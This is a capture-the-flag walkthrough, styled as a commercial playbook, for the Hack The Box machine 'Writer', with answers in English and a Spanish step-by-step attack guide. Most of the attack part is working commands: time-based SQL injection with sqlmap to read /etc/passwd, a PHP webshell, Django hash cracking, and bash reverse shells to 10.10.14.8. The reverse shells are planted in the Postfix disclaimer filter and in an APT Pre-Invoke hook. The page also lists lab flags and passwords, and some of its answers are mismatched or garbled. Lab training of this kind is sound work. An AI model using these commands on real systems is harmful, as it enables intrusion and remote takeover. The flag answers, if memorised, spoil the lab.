# ⚡ SecLabs Playbook: Writer

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Writer** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Writer` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many open TCP ports are listening on Writer?

* **Observed Evidence / Output:** 4

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the relative path on the webserver to the admin login form?

* **Observed Evidence / Output:** /administrative

![step_02.png](./images/step_02.png)

**The administrative dashboard shows "page likes" from what social media site?**

* **Observed Evidence / Output:** facebook

![step_03.png](./images/step_03.png)

> **Assessment Query / Target Milestone:** What is the password hash of [admin@writer.htb](mailto:admin@writer.htb)?

* **Observed Evidence / Output:** 118e48794631a9612484ca8b55f622d0

```jsx
sqlmap -r req --batch --dump
```

![step_04.png](./images/step_04.png)

> **Assessment Query / Target Milestone:** What user on Writer has the UID of 1000?

* **Observed Evidence / Output:** kyle

```jsx
sqlmap -r req --privileges
```

![step_05.png](./images/step_05.png)

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** What port is the writer2_project site listening on (only on localhost)?

* **Observed Evidence / Output:** /var/www/writer.htb/writer.wsgi

![step_07.png](./images/step_07.png)

**There is an SSRF vulnerability in the main site. What must the URL end with to be processed?**

* **Observed Evidence / Output:** .jpg

> **Assessment Query / Target Milestone:** What is the kyle user's password for SMB on Writer?

* **Observed Evidence / Output:** ToughPasswordToCrack

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What is the name of the Python file on the writer2_project share that is editable by kyle?

* **Observed Evidence / Output:** [views.py](http://views.py/)

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

![step_13.png](./images/step_13.png)

> **Assessment Query / Target Milestone:** What user is the website running as?

* **Observed Evidence / Output:** www-data

![step_14.png](./images/step_14.png)

connector = mysql.connector.connect(user='admin', password='ToughPasswordToCrack', host='127.0.0.1', database='writer')

> **Assessment Query / Target Milestone:** What is the kyle user's password for Writer?

* **Observed Evidence / Output:** marcoantonio

![step_15.png](./images/step_15.png)

![step_16.png](./images/step_16.png)

![step_17.png](./images/step_17.png)

**Submit the flag located in the kyle user's home directory.**

* **Observed Evidence / Output:** b71ab09c409142c4227c89665a84255a

![step_18.png](./images/step_18.png)

**There are two files in the filter group. One is named `disclaimer`. What is the full path to the other?**

* **Observed Evidence / Output:** /var/spool/filter

![step_19.png](./images/step_19.png)

> **Assessment Query / Target Milestone:** What user is the `disclaimer` file executed as?

* **Observed Evidence / Output:** john

![step_20.png](./images/step_20.png)

![step_21.png](./images/step_21.png)

![step_22.png](./images/step_22.png)

> **Assessment Query / Target Milestone:** What group is the john user in?

* **Observed Evidence / Output:** management

![step_23.png](./images/step_23.png)

> **Assessment Query / Target Milestone:** What is the full path of the directory that is writable by the management group?

* **Observed Evidence / Output:** /etc/apt/apt.conf.d

![step_24.png](./images/step_24.png)

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** d263b345667caec6cec7d572544434c2

![step_25.png](./images/step_25.png)

![step_26.png](./images/step_26.png)

![step_27.png](./images/step_27.png)

![step_28.png](./images/step_28.png)

![step_29.png](./images/step_29.png)

![step_30.png](./images/step_30.png)

> 
> 
> 
> ## 1) Recon
> 
> ```bash
> nmap -Pn -sC -sV -oN nmap.txt 10.10.11.101
> # Web expuesta, login; captura con Burp la petición y guárdala en "req"
> 
> ```
> 
> Opcionalmente fuzz:
> 
> ```bash
> ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
>      -u http://writer.htb/FUZZ -ic
> 
> ```
> 
> ---
> 
> ## 2) SQL injection (time-based) en `uname`
> 
> **Archivo `req`**: incluye método/URL/headers/body de la petición de login. Si hay sesión, añade la cookie **exacta** (ojo a mayúsculas):
> 
> ```
> Cookie: session=eyJ1c2VyIjoiYWRtaW4nIG9yICcxJz0nMS0tIC0ifQ....
> 
> ```
> 
> **Detección y estabilización:**
> 
> ```bash
> sqlmap -r req --cookie 'session=TU_COOKIE' \
>   --batch --risk=3 --level=5 --threads=1 --keep-alive \
>   --technique=T --time-sec=5 \
>   --answers="follow=Y,redirect=Y,resend=Y"
> 
> ```
> 
> **Problemas que viste aquí y solución:**
> 
> - Usar `SESSION=` (mayúsculas) → **no** es la cookie correcta → **usa `session=`**.
> - Rechazar 302/redirecciones → sqlmap **se atasca** → acepta `follow/resend`.
> - `time-based` siempre es lento → usa **threads=1** y ajusta **`-time-sec`** (2–5) estable.
> 
> ---
> 
> ## 3) Privilegios del usuario DB
> 
> ```bash
> sqlmap -r req --cookie 'session=TU_COOKIE' \
>   --batch --technique=T --time-sec=5 --threads=1 \
>   --privileges
> # Viste: privilege: FILE
> 
> ```
> 
> Tener `FILE` es lo que permite usar `LOAD_FILE()` y (a veces) `INTO OUTFILE` según `@@secure_file_priv`.
> 
> Comprobar política:
> 
> ```bash
> sqlmap -r req --cookie 'session=TU_COOKIE' --batch \
>   --technique=T --time-sec=3 \
>   --sql-query "SELECT @@secure_file_priv"
> 
> ```
> 
> ---
> 
> ## 4) La pregunta “UID 1000” **sin** leer todo `/etc/passwd`
> 
> Intentar `--file-read=/etc/passwd` con **time-based** te consumió horas. La solución es **extraer sólo los bytes mínimos**:
> 
> **Primero, verifica que puedes leer algo:**
> 
> ```bash
> sqlmap -r req --cookie 'session=TU_COOKIE' --batch \
>   --technique=T --time-sec=3 --threads=1 --no-cast --hex \
>   --sql-query "SELECT HEX(SUBSTRING(LOAD_FILE('/etc/passwd'),1,16))"
> # Debe devolver algo como 726F6F743A783A30 ("root:x:0")
> 
> ```
> 
> **Saca sólo el *username* con UID 1000 (rápido):**
> 
> ```bash
> sqlmap -r req --cookie 'session=TU_COOKIE' --batch \
>   --technique=T --time-sec=3 --threads=1 --no-cast --hex \
>   --sql-query "SELECT SUBSTRING_INDEX(
>                  SUBSTRING_INDEX(
>                    SUBSTRING(LOAD_FILE('/etc/passwd'),1,LOCATE(':1000:',LOAD_FILE('/etc/passwd'))),
>                  '\n',-1),
>               ':',1)"
> 
> ```
> 
> - Si sale vacío, prueba con `:1001:` (puede que el primer usuario real sea 1001):
> 
> ```bash
> --sql-query "SELECT SUBSTRING_INDEX(
>                SUBSTRING_INDEX(
>                  SUBSTRING(LOAD_FILE('/etc/passwd'),1,LOCATE(':1001:',LOAD_FILE('/etc/passwd'))),
>                '\n',-1),
>              ':',1)"
> 
> ```
> 
> **Por qué esto va rápido:** sqlmap sólo tiene que inferir **pocos caracteres** (el nombre), no miles.
> 
> ---
> 
> ## 5) Foothold (3 caminos, según entorno)
> 
> ### A) `-os-shell` de sqlmap
> 
> ```bash
> sqlmap -r req --cookie 'session=TU_COOKIE' --batch \
>   --technique=T --time-sec=3 --os-shell
> # Dentro:
> bash -c 'bash -i >& /dev/tcp/10.10.14.8/443 0>&1'
> 
> ```
> 
> ### B) Webshell con `-file-write` (si `secure_file_priv` lo permite)
> 
> ```bash
> echo '<?php system($_GET["c"]); ?>' > /tmp/s.php
> 
> sqlmap -r req --cookie 'session=TU_COOKIE' --batch \
>   --file-write=/tmp/s.php --file-dest=/var/www/html/s.php
> 
> # http://writer.htb/s.php?c=id
> 
> ```
> 
> ### C) Credenciales por hash (Django PBKDF2)
> 
> Si sacaste algo como `pbkdf2_sha256$...`:
> 
> ```bash
> printf 'user:pbkdf2_sha256$260000$SALT$HASH\n' > hashes.txt
> python3 /usr/share/john/django2john.py hashes.txt > jtr.txt
> john --wordlist=/usr/share/wordlists/rockyou.txt jtr.txt
> john --show jtr.txt
> 
> ```
> 
> **Error típico que tuviste:** “No password hashes loaded” → solucionado usando **`django2john.py`** y formato correcto.
> 
> **Estabiliza la TTY cuando tengas shell:**
> 
> ```bash
> python -c 'import pty; pty.spawn("/bin/bash")' 2>/dev/null || script -qc /bin/bash /dev/null
> stty rows 50 cols 150; export TERM=xterm
> 
> ```
> 
> ---
> 
> ## 6) Privesc fiable: grupo **filter** y Postfix **disclaimer**
> 
> Encuentra los ficheros del grupo:
> 
> ```bash
> find / -type f -group filter \
>   -not -path "/proc/*" -not -path "/sys/*" -not -path "/dev/*" \
>   -not -path "/run/*"  -not -path "/snap/*" -not -path "/var/lib/docker/*" \
>   -printf '%p\n' 2>/dev/null
> # Verás /etc/postfix/disclaimer y “el otro” del grupo.
> 
> ```
> 
> **Modificar `disclaimer`:**
> 
> Motivo: lo ejecuta Postfix como filtro; con `#!/bin/sh` suelen fallar payloads tipo `>&` y `/dev/tcp`. Cambiamos a `bash` y añadimos reverse.
> 
> ```bash
> cp /etc/postfix/disclaimer /tmp/disclaimer
> sed -i '1 s|/bin/sh|/bin/bash|' /tmp/disclaimer
> printf "\n# payload\bash -c 'bash -i >& /dev/tcp/10.10.14.8/4444 0>&1' &\n" >> /tmp/disclaimer
> chmod +x /tmp/disclaimer
> 
> ```
> 
> **Listener:**
> 
> ```bash
> rlwrap nc -lvnp 4444
> 
> ```
> 
> **Reposición continua (por si el servicio lo restaura):**
> 
> ```bash
> while true; do
>   cp /tmp/disclaimer /etc/postfix/disclaimer 2>/dev/null
>   sleep 0.2
> done
> 
> ```
> 
> **Disparar el filtro:**
> 
> Haz que pase un correo por Postfix (registro, contacto, reset, o un envío local si existe `mail`). En cuanto se ejecute el filtro, **entra la reverse** (según cómo corra el filtro, normalmente te sube a privilegios altos).
> 
> ---
> 
> ## 7) Alternativa que probaste: **APT hook** (por qué no subió)
> 
> Intentaste:
> 
> ```bash
> # (versión inicial que fallaba)
> echo 'apt::Update::Pre-Invoke {"..."};' > /etc/apt/apt.conf.d/000-shell
> 
> ```
> 
> **Problemas concretos que te frenaron:**
> 
> 1. El archivo **no** era `.conf` y/o la clave es **`APT::...`** (mayúsculas).
> 2. APT **parsea todo** ese directorio: dejaste un binario (`pspy64`) ahí → `apt-config dump` daba **Syntax error**.
> 3. Aunque lo dejes perfecto, necesitas que **APT se ejecute como root** (timer o `pkcon refresh`). En esta box, **es probable que no corra** automáticamente → el hook nunca se dispara.
> 
> **Arreglo de sintaxis (aun así no garantiza ejecución):**
> 
> ```bash
> mv /etc/apt/apt.conf.d/pspy64 /tmp/pspy64   # quitar el binario de ahí
> 
> cat > /etc/apt/apt.conf.d/000-pwn.conf <<'EOF'
> APT::Update::Pre-Invoke {
>   "bash -c 'bash -i >& /dev/tcp/10.10.14.8/443 0>&1' &";
> };
> EOF
> 
> apt-config dump | grep -nA2 'APT::Update::Pre-Invoke'
> 
> ```
> 
> **Pero** si no hay `pkcon`/timers ni `sudo apt update`, **no** se ejecuta y no escala. Por eso en *Writer* es más fiable el camino **disclaimer**.
> 
> ---
> 
> ## 8) Flags
> 
> ```bash
> # con foothold
> cat /home/*/user.txt
> 
> # tras privesc
> cat /root/root.txt
> 
> ```
> 
> ---
> 
> ## Por qué te costó (y cómo lo solucionaste)
> 
> - **SQLi time-based**: inherentemente **lenta**. Intentar `/etc/passwd` completo te quemó horas. Solución: **query mínima** con `LOCATE(':1000:')` y `SUBSTRING_INDEX` para traer sólo el nombre → segundos.
> - **Cookies y 302**: usar `SESSION` en vez de `session` (case-sensitive) y negar redirects hizo que sqlmap “no avanzara”. Solución: cookie correcta + `-answers="follow=Y,redirect=Y,resend=Y"`.
> - **`LOAD_FILE()` nulo/ruidoso**: sin comprobar `@@secure_file_priv` o leer bytes pequeños, parecía que “no funcionaba”. Solución: primero lee 16 bytes en HEX para validar.
> - **John “No password hashes loaded”** con Django: John quiere su **formato**. Solución: `django2john.py` o usar Hashcat `m 10000`.
> - **APT hook**: directorio de conf con archivos no válidos (`pspy64`) rompía el parser; y aunque lo arregles, **no hay proceso root** que ejecute APT regularmente → no escala. Solución: abandonar ese vector aquí y usar **Postfix `disclaimer`** (que sí se ejecuta bajo el contexto correcto).
> - **`/bin/sh` vs `/bin/bash`**: tus payloads usan `>&` y `/dev/tcp` (bash). Con `sh` fallan. Solución: cambiar shebang a `#!/bin/bash`.
> 
> ---
> 
> ## Chuleta rápida de comandos
> 
> **sqlmap estable (time-based):**
> 
> ```bash
> sqlmap -r req --cookie 'session=TU_COOKIE' \
>   --batch --risk=3 --level=5 \
>   --technique=T --time-sec=3 --threads=1 --keep-alive \
>   --answers="follow=Y,redirect=Y,resend=Y"
> 
> ```
> 
> **Comprobar `FILE` y `secure_file_priv`:**
> 
> ```bash
> sqlmap ... --privileges
> sqlmap ... --sql-query "SELECT @@secure_file_priv"
> 
> ```
> 
> **Leer 16 bytes de `/etc/passwd`:**
> 
> ```bash
> sqlmap ... --no-cast --hex \
>   --sql-query "SELECT HEX(SUBSTRING(LOAD_FILE('/etc/passwd'),1,16))"
> 
> ```
> 
> **Sacar username UID 1000 (rápido):**
> 
> ```bash
> sqlmap ... --no-cast --hex \
>   --sql-query "SELECT SUBSTRING_INDEX(
>                  SUBSTRING_INDEX(
>                    SUBSTRING(LOAD_FILE('/etc/passwd'),1,LOCATE(':1000:',LOAD_FILE('/etc/passwd'))),
>                  '\n',-1),
>               ':',1)"
> 
> ```
> 
> **Privesc `disclaimer`:**
> 
> ```bash
> cp /etc/postfix/disclaimer /tmp/disclaimer
> sed -i '1 s|/bin/sh|/bin/bash|' /tmp/disclaimer
> printf "\nbash -c 'bash -i >& /dev/tcp/10.10.14.8/4444 0>&1' &\n" >> /tmp/disclaimer
> chmod +x /tmp/disclaimer
> rlwrap nc -lvnp 4444
> while true; do cp /tmp/disclaimer /etc/postfix/disclaimer 2>/dev/null; sleep 0.2; done
> # luego fuerza el flujo de correo
> 
> ```
>

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
